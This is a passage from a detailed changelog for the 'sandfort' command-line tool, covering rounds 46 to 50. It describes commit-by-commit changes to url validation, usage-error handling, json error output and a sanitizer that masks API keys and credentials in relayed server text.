    in text mode a note goes to stderr: `note: userinfo was removed from the configured
    base url (...)`; under `--json` there is none. Bearer authorization with the API key remains.
  - The "not logged in" error comes before any url check. A `base_url` field in the profile that
    exists but is not a usable string is a malformed profile (`read_profile()`,
    `stored_base_url()`), which is not the same as a logged-out user.
  - The name check the SDK performs during `sandbox create` does not print a traceback (`quiet_name_check()`):
    the transport error record is discarded (create itself reports the same error cleanly), for the other
    records only the traceback is removed.
  - Changed files: `cli/src/sandfort_cli/config.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r50c.py` (new).
- **CLI: unified parser messages, angle brackets in the usage line and a "not found" code for a
  missed name** (ebf0922): changes in `cli/src/sandfort_cli/cmd_cmd.py`, `exec_cmd.py`, `keys.py` and
  `sandboxes.py`, new `tests/test_cli_r50d.py`.
  - `exec --timeout`, `key create --max-sandboxes` and the port of the `preview` command are accepted as text and
    converted in `parse_whole_number()`: a value that is not a whole number or is out of range gives the same
    usage error (`Invalid value for <opcija>: must be a whole number ..., got '<vrednost>'`,
    exit 2, the same wording under `--json` too); the port has a range of 1 to 65535.
  - Positional arguments in the usage line are written in angle brackets (`<sandbox>`, `<argv>...`,
    `<port>`, `<session-id>`, `<command-id>`, `<key-id>...`, `<name>`), not in curly ones.
  - A sandbox name that matches no live sandbox is reported under `--json` with the code `NOT_FOUND`
    (like a nonexistent id) with `"source": "client"` (`ref_errors()`); the text line and the exit code
    stay the same. It applies to `sandbox get`, `stop`, `start`, `reset`, `rm`, `exec`, `preview` and
    `cmd start`, `logs`, `kill`. An ambiguous name stays `CLI_ERROR`. (The `source` field was later
    removed, see the 72aed61 item below.)
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/exec_cmd.py`,
    `cli/src/sandfort_cli/keys.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r50d.py` (new).
- **CLI: the display keeps marks of real languages, `source` dropped from name misses, unified
  wrappers** (72aed61): changes in `cli/src/sandfort_cli/cp_cmd.py`, `output.py`, `sandboxes.py`,
  `sanitise.py`, `shell_cmd.py` and `snapshot.py`, new `tests/test_cli_r50f.py`.
  - The removal of invisible characters from displayed text was narrowed to the format category (Cf) and
    an explicit list of fillers (`is_hidden_in_display()`, `DISPLAY_FILLERS`). The mark
    categories (Mn, Me), zero-width joiners and variation selectors stay in the output, because they carry the meaning
    of Thai, Devanagari, Hebrew niqqud marks, Arabic harakat, decomposed accents
    and emoji sequences. Those marks serve only in the internal view used for matching (`is_invisible()`,
    `MATCH_ONLY_INVISIBLE`), so a key or userinfo interrupted by marks is still found and masked.
    After the display stripping, the credential and fragment masks go once more through the view for
    matching.
  - A name miss (`NOT_FOUND` under `--json`) no longer has the field `"source": "client"`: the name lookup
    (a list or get call) did reach the server, while `"source": "client"` means that no request
    of the failed step reached it.
  - The `ref_errors()` wrapper was extended to the remaining three commands: `snapshot create`, `cp` and `shell`
    now give the same `NOT_FOUND` code for a missed name.
  - One depth rule for `details` in both modes: the text line (`describe_details()`) and the json
    object go through the same `clean_value()`; the map that is passed in is level 0.
  - Truncation markers: a map or list cut at the limit of 50 entries ends with a marker
    (`{"…": "<n> more"}`, or `"… <n> more"` respectively), so the total count stays at the limit. Two keys
    that sanitise to the same text are both kept, the second gets the suffix `#<n>`.
  - Metavar subclass: `AngleArgument` (`output.py`) replaces the earlier patching of a method of the class
    `TyperArgument` for the whole process; typer's class stays untouched, and the installation is idempotent.
  - Logger name test: `tests/test_cli_r50f.py` checks that the SDK logger that the quiet name check
    silences at creation exists under the name `NAME_CHECK_LOGGER` and that the filter adds and removes only
    that logger.
  - Updated expectations: `tests/test_cli.py`, `tests/test_cli_r37.py`, `tests/test_cli_r48b.py` and
    `tests/test_cli_r50b.py` were adapted to the new behaviour.
  - Changed files: `cli/src/sandfort_cli/cp_cmd.py`, `cli/src/sandfort_cli/output.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `cli/src/sandfort_cli/sanitise.py`,
    `cli/src/sandfort_cli/shell_cmd.py`, `cli/src/sandfort_cli/snapshot.py`, `tests/test_cli.py`,
    `tests/test_cli_r37.py`, `tests/test_cli_r48b.py`, `tests/test_cli_r50b.py`,
    `tests/test_cli_r50f.py` (new).
- **Documentation: extent of the sanitiser, status 400/422, notes on the url and names** (e9313b6): only `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no
  code changes.
  - Guide: the sentence that limited the sanitiser to login, probes and usage errors was replaced
    with an accurate one: the sanitiser applies to text coming from the server on every command and to typer
    text errors. The rules for invisible characters, masking before stripping and
    the path-bound cut exception were extended.
  - Guide: a 403 whose body is not a server envelope intentionally does not take over the `x-request-id` added by
    the proxy (it is not a server id).
  - Guide: the REST API section separates three validation responses: the label filter (400,
    `VALIDATION_ERROR`, empty `details`), body and query type (422, `VALIDATION_ERROR`,
    `details.errors`) and a bad environment variable name (422, `UNPROCESSABLE`, names in
    `details.names`). A missed sandbox name gets `NOT_FOUND` with `"source": "client"`.
  - Guide: without an API key the "not logged in" error comes before the url check; userinfo in
    the configured url is stripped with a note, bearer stays; unified parser messages and angle
    brackets in the usage line.
  - `CHANGELOG.md`: round 49 received the real hash of the documentation item (24a2b39).
- **Documentation: round 50 review leftovers** (c328e95): only
  `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no code changes.
  - Guide: the server message in the shared error display is cut to the default transport limit of
    300 characters, not 600; the higher limit applies only to transport errors and the failed sandbox message.
  - Guide: the section on invisible characters now distinguishes the display (format only and the list of fillers) from
    the internal view used for matching (mark categories); marks of real languages stay in the output.
  - Guide: a name miss (`NOT_FOUND`) has no `"source"`, and it also covers `snapshot create`, `cp` and
    `shell`; the sentence that excluded them was removed.
  - `CHANGELOG.md`: the item for 72aed61, the line about the server message in the shared display, the wrapping of a long
    line in the round 49 item and the real hash (e9313b6) of the previous documentation item.

#### Round 49 (after tag `v0.1.0-beta.48`)
All items were committed to main after commit `23fe610` (round 48), in commit order: four
CLI fixes and documentation. Each is derived from the diff of the named commit. There is no spec regeneration
in this round.
- **CLI: the configured base url is checked as at login, never a traceback** (9ba375c):
  changes in `cli/src/sandfort_cli/config.py` and `cli/src/sandfort_cli/sandboxes.py`, new
  `tests/test_cli_r49.py`.
  - `SANDFORT_BASE_URL` and `base_url` from the profile go through the same structural checks as `login`
    (scheme, host, port, whitespace or brackets in the host, a url that local parsers reject) in the new
    function `check_configured_url()`, before the client is built. An unusable url gives the same
    single usage error (exit 2; under `--json` one `USAGE_ERROR` object) instead of a
    traceback. The error names the source: `SANDFORT_BASE_URL` or `base_url in <putanja profila>`.
  - The checks shared by login and configuration were moved to `reject_unusable_url()`; `perform_login`
    calls them from there, so login behaviour does not change.
  - Changed files: `cli/src/sandfort_cli/config.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r49.py` (new).
- **CLI: the sanitiser steps share the same notion of whitespace and key; nested bodies and long echoes
  handled** (dd29975): changes in `cli/src/sandfort_cli/sandboxes.py`, new `tests/test_cli_r49b.py`.
  - Discarding the tail after stripping: when the text is cut, the tail (a partial API key or a token with
    a colon or `//`) is examined only after control and invisible characters are removed, so inserted
    characters cannot hide them. A token is delimited only by a plain space; a token whose last url
    has a full authority (closed with `/`, `?` or `#`, for example a long path) stays.
  - Whitespace classes: every whitespace other than the plain one (tab, line breaks, vertical tab, form feed,
    separator controls, next-line, non-breaking and other Unicode spaces, line and
    paragraph separators) does not end userinfo in the first masking pass, and is later collapsed to a single space.
    Control characters that are not whitespace are removed (`HIDDEN_CONTROLS_RE`).
  - Key masking in the decoded copy: the own key is masked even when written as any
    mix of literal and percent-encoded characters, in both cases of hexadecimal digits
    (`key_pattern()`); a partial key at the cut is also recognised in percent-encoded form
    (`decoded_key_tail()`).
  - Foreign key-shaped tokens: every token `sf_` + at least 16 key characters in the relayed text
    is masked, not only the key from the call; a tail `sf_` with up to 15 characters at the cut is discarded.
  - Nested bodies: a response nested so deeply that the parser gives up (`RecursionError`) is treated
    as a body that is not json (not a status document, no error envelope), not as a traceback.
    The request id of the error envelope is read from the error itself, then from the envelope's `meta`, then from the
    `x-request-id` header.
  - Long echoes: a url longer than 2000 characters whose echo would be empty is shown only as `…`.
    The new local check `reject_long_host()` rejects a host longer than 253 characters (reason "the host is
    longer than 253 characters", usage error, exit 2).
  - Changed files: `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r49b.py` (new).
- **CLI: a single message for `--wait-timeout`, an upper bound on value echo, `--max-sandboxes`
  without a label and a clean array of scopes** (20adea2): changes in `cli/src/sandfort_cli/sandboxes.py`,
  `cli/src/sandfort_cli/keys.py` and `cli/pyproject.toml`, new `tests/test_cli_r49c.py`.
  - `--wait-timeout` (`sandbox create` and `sandbox start`) is accepted as text and converted in
    `parse_wait_timeout()`: a value that is not a number gets the same usage error (exit 2, also under
    `--json`) as `nan`, `inf`, zero and a negative number. Three messages: "requires --wait", "must be a
    finite number greater than 0" and both together.
  - A value the user typed (`--label`, `--env`, `--expires-at`) that the usage error message
    repeats is cut separately to 120 characters (`echo_value()`), so the reason after it survives
    the limit on the whole message.
  - `key create --max-sandboxes` without any `--label` is a usage error (exit 2, option
    `--label`, message "at least one KEY=VALUE is required with --max-sandboxes"); previously a client
    error with exit 1.
  - The remainder of scopes beyond the limit of 20 is no longer an "and N more" entry in the array: `missing_scopes`
    is a clean array of names, and the count is in the new numeric field `missing_scopes_beyond_cap` (in a login success
    with a `limited-scope` key, in the `details` of the `--require-verified` error). The text line
    of scopes ends with ", and N more".
  - `cli/pyproject.toml`: dependency `typer<0.28` (the help layout and the usage error style were tested
    on the 0.27 line). `tests/test_cli_r48.py` was adapted to the new field; it is only the first of six older
    test modules adapted to intended behaviour changes in this round, the other five are in f436e12
    below.
  - Changed files: `cli/pyproject.toml`, `cli/src/sandfort_cli/keys.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r48.py`, `tests/test_cli_r49c.py` (new).
- **Documentation: family of malformed urls, error code on a failed probe, round 49 changes
  and the placeholder convention** (eaa80ff): documentation only, no code changes.
  - `marketing/pilot/beta-connect-guide.md`: the sentence saying that a url found only by the status probe
    is a "client error with exit 1" is outdated; a url with an unclosed IPv6 bracket is a usage
    error (exit 2) with the reason `malformed brackets in the host`. The list of reasons was extended
    with the other reasons from the code (host longer than 253 characters, whitespace or a control character in the host, a url that
    cannot be parsed). The table row for a failed status probe no longer mentions an unusable url.
  - Same guide: a failed status probe carries the client code `CLI_ERROR` with empty `details` (no
    `server_code` field); the example in the advice on the placement of `--json` always names the same command, which is now
    stated; all changes from 9ba375c, dd29975 and 20adea2 listed above are documented.
  - `docs/operations.md`: the note on paths also explains the difference between `.context/` and `context/`, and
    the placeholder convention (angle brackets or a plain word as in the CLI help; curly braces only
    in REST paths from the OpenAPI document) is recorded in the same note. There were no items with curly
    braces in command lines in the runbook; in REST paths they remain.
  - `CHANGELOG.md`: round 48 received the real hash of the documentation item (24ce96a).
- **CLI: bounded key-shape mask, recursion guard, typer upper bound in the root and
  adapted assertions** (f436e12): changes in `cli/src/sandfort_cli/config.py`,
  `cli/src/sandfort_cli/sandboxes.py` and the root `pyproject.toml`, five older test modules.
  - Left boundary of the key-shape mask: `KEY_SHAPE_RE` does not start after a letter or digit, so a longer
    identifier that merely contains the prefix `sf_` in the middle stays untouched. A token that does not follow
    an alphanumeric character (start of text, `=`, `(`, `_`, `-`) is still masked. New tests
    are in `tests/test_cli_r47.py`.
  - `load_profile()` also catches `RecursionError`: a profile file nested so deeply that the parser
    gives up is treated as an unreadable profile (client error, exit 1, message "profile
    <path> is unreadable; run 'sandfort login' again"), not as a traceback. The new test is in
    `tests/test_cli_r47.py`.
  - The help of the `login` command and the result description (`login_payload()`) mention `missing_scopes_beyond_cap`:
    the number of missing scopes the server named beyond the transport limit, `0` when there are none.
  - Root `pyproject.toml`: dependency `typer<0.28`, the same upper bound as in
    `cli/pyproject.toml` from 20adea2; previously it was unbounded in the root.
  - The earlier claim in the 20adea2 item that only `tests/test_cli_r48.py` was adapted was correct
    at the time, but incomplete: this commit adapts five more older modules to the intended
    behaviour changes of this round, so the total is six. `tests/test_cli_keys_r31.py` and
    `tests/test_cli_r37.py`: `key create --max-sandboxes` without `--label` is a usage error (exit
    2, the message names `--label`), and an unusable base url from the environment gives a usage error
    (exit 2) with the variable name. `tests/test_cli_r45.py`, `tests/test_cli_r46.py` and
    `tests/test_cli_r47.py`: the expected json objects contain `"missing_scopes_beyond_cap": 0`.
  - Changed files: `cli/src/sandfort_cli/config.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `pyproject.toml`, `tests/test_cli_keys_r31.py`, `tests/test_cli_r37.py`,
    `tests/test_cli_r45.py`, `tests/test_cli_r46.py`, `tests/test_cli_r47.py`.
- **Documentation: correction of the round 49 item on changed test modules** (24a2b39): only
  `CHANGELOG.md`, no code changes. The 20adea2 item now says that `tests/test_cli_r48.py` is the first of
  six adapted modules; the literal `ovaj commit` from the eaa80ff documentation item was replaced with
  its hash.

#### Round 48 (after tag `v0.1.0-beta.47`)
All items were committed to main after commit `69f53d6` (round 47), in commit order: CLI
sanitizer, CLI usage and documentation. Each is derived from the diff of the named commit.
There is no spec regeneration in this round.
- **CLI: linear-time sanitizer with bounded input, upper bound for scopes and
  `server_code` in `--require-verified` details** (347d7ae): changes in
  `cli/src/sandfort_cli/sandboxes.py`, new tests in `tests/test_cli_r48.py`.
  - The raw text is cut to 2000 characters before any rule runs, so the running time
    does not depend on what the server sends; the userinfo patterns use lookbehind and possessive
    quantifiers. A fragment at the cut that is only the beginning of an api key is dropped, and text cut
    this way always ends with `…`.
  - Userinfo is removed before control sequences are removed as well (a control character in a password cannot
    hide the rest of the url). The api key is masked in url-encoded forms too. Unicode tag characters
    (U+E0000 to U+E007F) are removed as invisible.
  - The reason for a failed status probe and the url repeated in messages now pass through the same
    sanitizer (previously only url masking). The url in a message is cut separately to 200 characters, the usage
    error message to 600 (previously 300), so the reason after the url survives.
  - At most 20 names of missing scopes are carried over from the response, the rest is a single entry
    `and N more`.
  - A negative port counts as out of range. In the `details` of the `--require-verified` error, the field
    `server_code` was added when the server envelope sent a code (a 403 without an envelope has none); the value is
    sanitized.
  - Changed files: `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r48.py` (new).
- **CLI: hint in strict mode, single usage error for an invalid url, label and
  `--expires-at`** (1f4eb30): changes in `cli/src/sandfort_cli/main.py`, `sandboxes.py` and `keys.py`,
  new `tests/test_cli_r48b.py`.
  - Strict mode (`--require-verified`): the hint never offers `--verify-key` or `--no-verify`; it says
    "retry" or check the base url, then "or drop --require-verified if saving without the key
    check is acceptable". A failed status probe says "check the url and retry".
  - An `--expires-at` that is not ISO 8601 or has no time zone, and a `--label`/`--env` that is not
    `KEY=VALUE`, are now usage errors (exit 2, option name in the message) instead of a client error with
    exit 1. The check runs before any request and before the profile is read (`key create`, `sandbox create`,
    `sandbox list`).
  - Every url rejected locally at login (unsupported scheme, no host including `http://` and
    `https:///`, a port that is not a number such as `invalid port`, port out of range) is one family: the same
    wording, usage error with exit 2. The port is checked before the `--no-verify` branch, so an
    inconsistency cannot be saved even without the check. An empty port (`host:`) is accepted.
  - Calling a command group without a command under the global `--json` prints one json object
    `USAGE_ERROR` (exit 2) without help text; text mode still shows help. A misplaced `--json` (after the command)
    gets the addition "--json is a global option and belongs before
    the command, for example: sandfort --json sandbox list".
  - `--wait-timeout` without `--wait` and with an invalid value gives one message: "requires --wait,
    and must be a finite number greater than 0".
  - Changed files: `cli/src/sandfort_cli/main.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `cli/src/sandfort_cli/keys.py`, `tests/test_cli_r47.py`, `tests/test_cli_r48.py`,
    `tests/test_cli_r48b.py` (new).
- **Documentation: usage errors and sanitizer from round 48, paragraph on the login error code, link to the
  guide, note on paths** (24ce96a): documentation
  only, no code changes.
  - `marketing/pilot/beta-connect-guide.md`: one sentence that on a failed key check the
    `error.code` is always `CLI_ERROR`, and the server code is read from `error.details.server_code`; in the
    sanitizer, "masked" for userinfo was replaced with "removed" (userinfo is removed without a marker), and
    the tradeoff says that even a host with a dot without a port and path does not trigger the rule for bare userinfo;
    `--json` is described as a global option that goes BEFORE the command, with an example; all
    changes from 347d7ae and 1f4eb30 listed above are documented.
  - `docs/beta-terms.md`: the guide path in plain text was replaced with a link to the published page
    https://docs.sandfort.dev/guide.html.
  - `docs/operations.md`: a note at the top that paths such as `deploy/k8s/` are paths in the repository,
    not links on the documentation site.
  - `CHANGELOG.md`: round 47 got items for 69f53d6 and 6a5b392 (the real hash of the documentation item
    98b6dfb is already recorded).
- **Test: robust pairing of the kernel interrupt process under load** (0babb81): changes only in
  `tests/test_code_context_interrupt.py`, no change to product code.
  - The new helper `ready_sleeper()` starts a sleeper process and waits for its `ready` signal (up to 30 s,
    `select` on stdout) before the test sends SIGINT. Under load, a SIGINT that arrives while a fresh interpreter
    is still importing modules can swallow the startup code, so the process never finishes;
    the handshake rules this out.
  - Two tests of the interrupt script (`..._signals_the_process_whose_cmdline_names_the_directory` and
    `..._writes_the_target_before_signalling`) use `ready_sleeper()` instead of `sleeper()`.
  - Changed files: `tests/test_code_context_interrupt.py`.
- **CLI: structural local url check on every path, dropping a cut token,
  masking of the url-encoded own key and of whitespace in the password, hint about `--json` only when json
  mode is not enabled** (1999436): changes in `cli/src/sandfort_cli/main.py` and
  `cli/src/sandfort_cli/sandboxes.py`; updated assertions in `tests/test_cli_r37.py`,
  `tests/test_cli_r45.py`, `tests/test_cli_r46.py`, `tests/test_cli_r48.py` and
  `tests/test_cli_r48b.py`. Complements the items 347d7ae and 1f4eb30 above (does not change them).
  - The new check `reject_malformed_url` runs before the `--no-verify` branch, so even an unsaved login
    (`--no-verify`) rejects a structurally invalid url. It rejects a space or control character in the host,
    brackets that do not enclose the whole host (an unclosed IPv6 bracket, text after it) and every url that the
    local parsers reject (`urlsplit` and `httpx.URL`, the one used by requests). The reason is a fixed
    phrase, because the parser message can quote parts of the url. Thus the whole family of locally rejected
    urls from item 1f4eb30 (scheme, host, port) covers this case as well: the same wording, usage
    error with exit 2, nothing is sent or saved. The helper `url_authority()` was extracted, which
    is shared by the host, port and structure checks.
  - Cut token: when the raw text is cut to 2000 characters, the last token (up to a
    space) that contains a colon is also dropped. A url cut inside the userinfo no longer has an `@` by which it could be
    recognized, so the part of the password before the cut would otherwise be printed (`drop_partial_url()`). Tab, carriage
    return and newline do not end a token. This complements the dropping of a partial api key from
    347d7ae.
  - Masking of the own key also covers fully percent-encoded forms (`_ - . ~` are encoded too,
    which standard encoding leaves alone, as is the form in which every byte is encoded), each
    with uppercase and lowercase hexadecimal letters (`key_forms()`).
  - Whitespace in the password: the first userinfo masking pass on the raw text (before flattening
    whitespace) allows tab, carriage return and newline inside the userinfo of a url, with or without a
    scheme (`mask_raw_userinfo()`), so a line break in the password cannot split a url into an unmasked
    prefix of the password and the host.
  - The hint about the placement of `--json` (`add_json_placement_hint`) is added only when json mode is not already
    enabled: with a leading `--json` the claim "belongs before the command" would be wrong. The message of the
    json usage error object does not change in this case; the text error frame keeps the hint.
  - Test: the sanitizer time budget in `tests/test_cli_r48.py` was raised from 0.5 s to 1 s (the bounded
    work takes milliseconds; the limit is wider so that a slow CI runner does not cause a flaky test), and the test was
    renamed to `..._finishes_within_the_budget`. New tests cover the structural check,
    the cut token, encoded key forms, whitespace in the password and the hint about `--json`; assertions in the modules
    r37, r45, r46, r48 and r48b were adjusted to the single usage error and the new behavior.
    `tests/test_code_context_interrupt.py` got only a comment about the diagnosis of the earlier instability
    (SIGINT arrives before the new interpreter installs the default handler).
  - Changed files: `cli/src/sandfort_cli/main.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r37.py`, `tests/test_cli_r45.py`, `tests/test_cli_r46.py`,
    `tests/test_cli_r48.py`, `tests/test_cli_r48b.py`, `tests/test_code_context_interrupt.py`.
- **Test: assertions for key creation from round 31 expect the usage error exit code** (b0cc9bc):
  changes only in `tests/test_cli_keys_r31.py`, no change to product code.
  - `key create ... --expires-at` without a time zone is now asserted as exit 2 (usage error from
    1f4eb30), not exit 1; the message still contains "timezone". The case `--max-sandboxes` without
    `sandbox_labels` remains exit 1 (client error).
  - An assertion was added for `--json`: stderr is empty, `error.code` is `USAGE_ERROR`, `error.source`
    is `client`, and the message contains "timezone". The request is still not sent (0 calls of the route).
  - Changed files: `tests/test_cli_keys_r31.py`.

#### Round 47 (after tag `v0.1.0-beta.46`)
All items were committed to main after commit `468c6cc` (round 46), in commit order: CLI
login and documentation. Each is derived from the diff of the named commit. There is no spec regeneration in this
round.
- **CLI: shared sanitizer of text relayed from the server, option `--require-verified`, json usage errors
  across the whole CLI and earlier rejection of an invalid port** (5e56c1c): changes in
  `cli/src/sandfort_cli/sandboxes.py` and `cli/src/sandfort_cli/main.py`, new tests in
  `tests/test_cli_r47.py`.
  - Text that the CLI relays from the server (the build value in the status line, code, message, request id and
    scope names from the key check response), the reason for a failed key check request, the url
    in messages about an invalid url and the usage error message pass through the same sanitizer, in
    both text and json mode: the key the user supplied is masked (`***`) wherever it appears,
    userinfo is masked even without a scheme (`//user:password@host`, `user:password@host`), query values and
    fragment are masked, terminal escape and control sequences (OSC, CSI, other escape sequences,
    backspace, newlines) and invisible format characters (zero-width, bidi controls) are removed,
    runs of whitespace become a single space, and the field is cut to 300 characters with an ellipsis (`…`).
    A build value that is empty after that is shown as `build unreported`. The reason for a failed
    status probe keeps only the earlier url masking.
  - New option `login --require-verified` (strict mode for bootstrap scripts): it implies the key check
    and succeeds only when the check is answered with 2xx. A 403 with a server envelope (`limited-scope`)
    and a 403 without an envelope (`not-checked`) now end with exit code 1 and nothing is saved (the existing
    profile stays); the json error object carries `key_status`, `missing_scopes` (when the
    server names them) and `request_id` (when it sent one) in `details`. It cannot be combined with `--no-verify`
    (usage error, exit 2); with `--verify-key` it is allowed and changes nothing.
  - The json object of a successful login: a `limited-scope` key adds `missing_scopes` and `request_id`
    (`null` when the server did not send it); the new field `userinfo_removed: true` exists only when
    userinfo was removed from the saved url. The text success line for a 403 without an envelope reads
    `Profile saved to <path>; the api key was not verified` instead of `Logged in; ...`.
  - An empty `--api-key`, an empty `--base-url` and an unsupported scheme (a url that does not start with `http://` or
    `https://`) are now usage errors with exit code 2 (previously a client error with exit 1).
  - A port outside the range 1-65535 (including 0) is caught in advance, before any request, as "is not a
    valid url (port out of range 1-65535); nothing was sent" (`"source": "client"`, exit 1);
    a port that is not a number remains at the probe.
  - With the global option `--json` given before the command, a usage error anywhere in the CLI (bad
    option value, missing argument) is printed as a single json object (`USAGE_ERROR`,
    `"source": "client"`, exit 2) instead of the framed usage box. Text mode keeps the frame,
    and a group called without arguments still shows help.
  - Changed files: `cli/src/sandfort_cli/main.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r47.py` (new).
- **CLI: rule for bare userinfo adapted to email addresses** (0653fe2): change in
  `cli/src/sandfort_cli/sandboxes.py`, updated tests and two new regression tests.
  - `BARE_USERINFO_RE` masks `user:password@host` without a scheme only when it looks like a url authority, i.e. when
    the host is followed by a port or path (`user:pw@host.internal:8443`, `user:pw@host.internal/path`).
    The scheme-relative form (`//user:password@host`) is still always masked. Ordinary email addresses
    and label-email pairs in relayed server text (`mailto:support@example.com`,
    `contact:ops@example.com`, `help@example.com`) remain unchanged.
  - Tradeoff: a fully bare `user:password@plainword`, without a port and without a path, is deliberately no longer
    masked because it is indistinguishable from a label followed by an email address.
  - Five older checks updated: in `tests/test_cli.py`, `tests/test_cli_r44.py` and
    `tests/test_cli_r46.py` an invalid or empty `--base-url` and `--api-key` expect exit code 2
    (usage error) instead of 1; in `tests/test_cli_r45.py` and `tests/test_cli_r46.py` the json object of a
    `limited-scope` key also expects the fields `missing_scopes` (`[]`) and `request_id`. In
    `tests/test_cli_r47.py` the bare userinfo examples got a port so that they stay masked.
  - Two new regression tests in `tests/test_cli_r47.py`: an error that is not a usage error does not
    become `USAGE_ERROR` under `--json` (`--require-verified` after a 403 gives `CLI_ERROR`, exit 1,
    nothing is saved), and an ordinary email address in a relayed server message survives the sanitizer in
    text and in json mode. Alongside them, parametrized checks were added that email forms do not
    change and that the userinfo of authority forms is still masked.
  - Changed files: `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli.py`,
    `tests/test_cli_r44.py`, `tests/test_cli_r45.py`, `tests/test_cli_r46.py`,
    `tests/test_cli_r47.py`.
- **Documentation: corrected paragraph on the userinfo note, `--require-verified`, sanitization, json
  fields and usage errors, path markers** (98b6dfb): documentation
  only, no code changes.
  - `CHANGELOG.md`: the round 46 item for the documentation commit got the real hash (44654c3).
  - `marketing/pilot/beta-connect-guide.md`, `login`: the paragraph on userinfo was rewritten according to the behavior of the
    CLI. The note `note: userinfo was removed from the saved base url (...)` is printed only on a
    successful login whose url carried userinfo (in json mode this is the field `userinfo_removed`);
    a url with an empty host after removal is rejected without a note. The previous wording linked
    the note to a rejected url, which the CLI does not do. An overlong line was wrapped.
  - Guide, same section: documented the behavior from 5e56c1c (sanitization of relayed text, json
    fields `missing_scopes`, `request_id` and `userinfo_removed`, semantics of `--require-verified`, exit 2
    for an empty key or url and an unsupported scheme, early rejection of an out-of-range port, json usage errors
    across the whole CLI); the outcome table was extended with the column "With `--require-verified`".
  - Guide: the visible label of the link to the beta terms is no longer a repo path (`docs/beta-terms.md`) but
    "beta terms"; a note was added that a path in `backtick`s that is not a link (e.g.
    `openapi/sandfort.v1.json`) denotes a file in the maintainer's repository, not a url of the documentation
    site, and the same marker accompanies individual mentions of that path. The guide has no
    cross-references to the runbook.
- **Test: login checks from round 37 expect the usage error exit code** (69f53d6): tests only
  (`tests/test_cli_r37.py`), no code changes. An invalid `--base-url` and an empty `--api-key` at
  login expect exit 2 and the code `USAGE_ERROR` instead of a client error with exit 1.
- **Documentation: sanitizer tradeoff for email addresses and an item for post-review fixes**
  (6a5b392): documentation only, no code changes. `CHANGELOG.md` got an item for 0653fe2 and the real
  hash (98b6dfb) for the documentation item of this round; `marketing/pilot/beta-connect-guide.md`
  describes the rule for bare userinfo and the tradeoff for a bare `user:password@plainword`.

#### Round 46 (after tag `v0.1.0-beta.45`)
All items were committed to main after commit `8d69f4d` (round 45), in commit order: test,
CLI login, documentation and fixes after review. Each is derived from the diff of the named commit. There is no spec regeneration in
this round.
- **Test: json checks for `login` expect the `key_verified` field** (656e111): tests only
  (`tests/test_cli.py`, `tests/test_cli_r44.py`), no code changes.
- **CLI: `login --verify-key` carries the server error, the `key_status` field and a saved profile without
  userinfo** (ea8b60b): changes in `cli/src/sandfort_cli/sandboxes.py`.
  - The key check reads the response body: the body is the "server's" only if it is a JSON object with
    `"success": false`. For a 403 with that envelope, the line remains "key probably valid, but
    lacks the scope to read sandboxes" and adds the scope names from `details.missing_scopes` and
    the request id when present. A 403 without the envelope (proxy, login page) no longer claims the key
    is valid: it prints `api key: NOT verified; the 403 answer (...) did not come from the server's API`,
    the profile is saved, and the fields are `key_verified: false` and `key_status: "not-checked"`.
  - Errors for 401 and other statuses name the server's code, message and request id when the envelope
    parses; 3xx gets a redirect hint, 5xx gets a hint to retry or to
    log in without the option. In json mode the error object carries `details` with `server_code` and
    `request_id`.
  - New json field `key_status` with three values: `verified`, `limited-scope`, `not-checked`.
    The older field `key_verified` (`true`, `"limited-scope"`, `false`) remains for compatibility.
  - Userinfo (`user:password@`) is also removed from the url saved to the profile, with the note `note:
    userinfo was removed from the saved base url (...)`; the same url that was checked is saved.
  - Masking: the fragment in the printed url becomes `#***`. The `http`/`https` scheme in any
    letter case is accepted and saved in lowercase. A url that cannot be used (disallowed url
    or unsupported scheme) gives the message "is not a valid url ... nothing was sent".
  - In json mode `login` asks no questions: a missing `--base-url` or `--api-key` gives a single
    object `{"error": {...}}` with `code` `USAGE_ERROR` and exit code 2. In text mode
    the value is still requested by prompt.
  - Changed files: `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r46.py` (new).
- **Documentation: `--verify-key` outcome table, new `login` behavior, absolute link to the beta terms
  and default values of the key list** (44654c3):
  documentation only, no code changes.
  - `CHANGELOG.md`: the round 45 item for the documentation commit received the real hash (8d69f4d).
  - `marketing/pilot/beta-connect-guide.md`, `login`: compact table of key check outcomes (response,
    whether the profile is saved, exit code, json fields) for 2xx, 403 with envelope, 403 without envelope, 401,
    other status, failed request, `--no-verify` and the default flow; the prose remains, the table carries
    the matrix.
  - Guide, same section: documented the behavior from ea8b60b (userinfo removed from the saved
    url with a note, the `key_status` field and the older `key_verified`, fragment masking, scheme regardless of
    letter case, json usage error object when the key is missing); the paragraph on
    credentials in the url was rewritten because "saved as entered" no longer holds.
  - Guide: relative links to `docs/beta-terms.md` (path `../../`) replaced with the absolute
    `https://docs.sandfort.dev/beta-terms.html`, because the relative path does not resolve on the
    documentation site where the guide is published.
  - Guide, "Managing API keys": one sentence says the defaults differ
    (the SDK method and the HTTP list return all keys, while `sandfort key list` hides revoked ones without
    `--all`), so the two statements do not read as a contradiction.
- **CLI: fixes after the round 46 review — userinfo masking in carried reasons, fragment only
  in url context, retry hints on 408/429 and rejection of an empty host** (c243703): changes
  in `cli/src/sandfort_cli/sandboxes.py`.
  - Userinfo (`user:password@`) is now masked anywhere in text carried in an error message
    (the reason from a transport error or a server message), not only at the start of a url; the pattern stops at
    a space, so it does not swallow surrounding words.
  - The fragment is masked (`#***`) only when it follows a url-like token (`://` earlier in the same word);
    a marker such as `issue #123` in a message is left untouched.
  - The hint "retry or login without --verify-key" that applied to 5xx now also applies to 408 and 429 on
    the key check; other statuses still get a hint to check the base url.
